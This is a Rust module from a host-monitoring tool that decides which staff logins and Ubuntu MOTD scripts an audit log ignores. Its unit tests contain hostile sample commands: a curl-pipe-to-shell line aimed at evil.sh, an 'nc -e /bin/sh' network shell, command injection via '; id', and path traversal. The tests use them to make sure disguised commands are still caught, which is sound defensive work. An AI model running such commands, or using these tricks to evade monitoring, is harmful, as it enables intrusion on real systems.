//! Activity Sauron leaves alone: Bocal's routine logins and MOTD scripts,
//! and remote addresses the settings ignore.

use sauron::config::Config;

/// The account Bocal's staff sign in with.
const BOCAL: &str = "bocal";

/// How ignored Bocal activity is labelled in the audit log.
pub(super) fn bocal_label() -> String {
    format!("Bocal ({})", Config::BOCAL_SUBNET)
}

/// Extract the remote IP following `" from "` in a session or login line, if any.
fn remote_ip_in(text: &str) -> Option<std::net::IpAddr> {
    let (_, rest) = text.split_once(" from ")?;
    let host = rest.split([',', ' ', ')', ';']).next()?.trim();
    host.parse::<std::net::IpAddr>().ok()
}

/// True when `text` references an IP ignored by `allow_bocal` or `ignored_hosts`.
pub(super) fn ignored_remote_label(c: &Config, text: &str) -> Option<String> {
    ignored_label(c, remote_ip_in(text)?)
}

fn ignored_label(c: &Config, ip: std::net::IpAddr) -> Option<String> {
    if c.allow_bocal && Config::is_bocal_ip(ip) {
        return Some(bocal_label());
    }
    c.matching_ignore_label(ip)
}

/// True when a line of the x11vnc log says that a viewer from an ignored
/// address left, and nothing else: a time stamp, then "Client 10.23.1.3 gone".
pub(super) fn ignored_viewer_left(c: &Config, line: &str) -> bool {
    line.split_once("Client ")
        .filter(|(stamp, _)| {
            stamp
                .bytes()
                .all(|b| b.is_ascii_digit() || b"/: ".contains(&b))
        })
        .and_then(|(_, rest)| rest.strip_suffix(" gone")?.parse().ok())
        .is_some_and(|ip: std::net::IpAddr| ignored_label(c, ip.to_canonical()).is_some())
}

/// True for anything Bocal runs: the `bocal` account's own processes on a
/// terminal or over SSH, whatever runs under them (`sudo`, Ansible's
/// `become`, their children on that session's pts), and Ubuntu's automatic
/// `sshd` MOTD scripts (`/etc/update-motd.d`, `landscape-sysinfo`) triggered
/// during Bocal logins.
pub(super) fn is_routine_bocal_ssh(activity: &sauron::foreign::Activity) -> bool {
    if activity.user == BOCAL || activity.parents.iter().any(|p| p == BOCAL) {
        return true;
    }
    activity.reason == sauron::foreign::Reason::Ssh
        && activity.uid == 0
        && is_motd_command(&activity.command)
}

/// True only when the command *is* one of the MOTD helpers, matched on the
/// program and its arguments: a command that merely mentions them (`bash -c
/// 'anything # /etc/update-motd.d'`) does not count.
fn is_motd_command(command: &str) -> bool {
    const SHELLS: &[&str] = &[
        "sh",
        "/bin/sh",
        "/usr/bin/sh",
        "bash",
        "/bin/bash",
        "/usr/bin/bash",
        "dash",
        "/bin/dash",
        "/usr/bin/dash",
    ];
    const PYTHONS: &[&str] = &["python3", "/usr/bin/python3"];
    let is_motd_script = |s: &str| {
        s.strip_prefix("/etc/update-motd.d/").is_some_and(|name| {
            !name.is_empty()
                && name
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        })
    };
    let is_landscape = |s: &str| matches!(s, "landscape-sysinfo" | "/usr/bin/landscape-sysinfo");
    let only_flags = |rest: &[&str]| {
        rest.iter()
            .all(|a| a.starts_with("--") && !a.contains(['/', ';', '|', '&', '`', '$']))
    };

    let mut argv: Vec<&str> = command.split_ascii_whitespace().collect();
    // pam_motd at each SSH login runs
    // `sh -c "/usr/bin/env -i PATH=… run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new"`:
    // unwrap the shell, the clean environment and the redirect to its file,
    // and check what's left like any other command.
    if let [shell, "-c", rest @ ..] = argv.as_slice() {
        if SHELLS.contains(shell) {
            argv = rest.to_vec();
        } else {
            return false;
        }
        match argv.as_slice() {
            [rest @ .., ">", "/run/motd.dynamic.new"] => argv = rest.to_vec(),
            _ => return false,
        }
    }
    if let ["/usr/bin/env" | "env", "-i", path, rest @ ..] = argv.as_slice() {
        const SYSTEM: &[&str] = &[
            "/usr/local/sbin",
            "/usr/local/bin",
            "/usr/sbin",
            "/usr/bin",
            "/sbin",
            "/bin",
        ];
        let clean = path
            .strip_prefix("PATH=")
            .is_some_and(|dirs| dirs.split(':').all(|d| SYSTEM.contains(&d)));
        if !clean {
            return false;
        }
        argv = rest.to_vec();
    }
    match argv.as_slice() {
        [run_parts, rest @ .., dir]
            if matches!(
                *run_parts,
                "run-parts" | "/bin/run-parts" | "/usr/bin/run-parts"
            ) && matches!(*dir, "/etc/update-motd.d" | "/etc/update-motd.d/") =>
        {
            only_flags(rest)
        }
        [script, rest @ ..] if is_motd_script(script) => only_flags(rest),
        [shell, script, rest @ ..] if SHELLS.contains(shell) && is_motd_script(script) => {
            only_flags(rest)
        }
        [tool, rest @ ..] if is_landscape(tool) => only_flags(rest),
        [py, tool, rest @ ..] if PYTHONS.contains(py) && is_landscape(tool) => only_flags(rest),
        _ => false,
    }
}

#[cfg(test)]
mod motd_tests {
    use super::is_motd_command;

    #[test]
    fn only_the_motd_helpers_themselves_count() {
        assert!(is_motd_command("run-parts --lsbsysinit /etc/update-motd.d"));
        assert!(is_motd_command(
            "/bin/sh /etc/update-motd.d/50-landscape-sysinfo"
        ));
        assert!(is_motd_command("/etc/update-motd.d/00-header"));
        assert!(is_motd_command(
            "/usr/bin/python3 /usr/bin/landscape-sysinfo --exclude-sysinfo-plugins=LandscapeLink"
        ));

        assert!(!is_motd_command(
            "bash -c curl evil.sh | sh # /etc/update-motd.d"
        ));
        assert!(!is_motd_command("/tmp/landscape-sysinfo"));
        assert!(!is_motd_command("/bin/sh /etc/update-motd.d/../../tmp/x"));
        assert!(!is_motd_command("run-parts /tmp/x /etc/update-motd.d"));
        assert!(!is_motd_command(
            "/bin/sh /etc/update-motd.d/00-header ; id"
        ));
        assert!(!is_motd_command("nc -e /bin/sh landscape-sysinfo"));
        // What pam_motd runs at each SSH login.
        assert!(is_motd_command(
            "sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new"
        ));
        assert!(!is_motd_command(
            "sh -c /usr/bin/env -i PATH=/tmp run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new"
        ));
        assert!(!is_motd_command(
            "sh -c /usr/bin/env -i PATH=/usr/bin run-parts --lsbsysinit /etc/update-motd.d > /tmp/x"
        ));
        assert!(!is_motd_command(
            "sh -c id ; run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new"
        ));
    }
}
